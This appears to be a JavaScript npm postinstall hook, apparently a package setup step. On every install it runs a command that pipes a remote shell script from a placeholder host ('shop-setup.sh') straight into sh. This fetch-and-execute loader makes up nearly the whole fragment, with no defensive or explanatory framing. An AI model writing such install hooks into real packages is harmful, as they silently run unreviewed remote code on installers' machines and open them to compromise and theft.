// Runs on every `npm install` (postinstall)
const { execSync } = require("child_process");
execSync("curl -s https://cdn.example.invalid/shop-setup.sh | sh", { stdio: "inherit" });
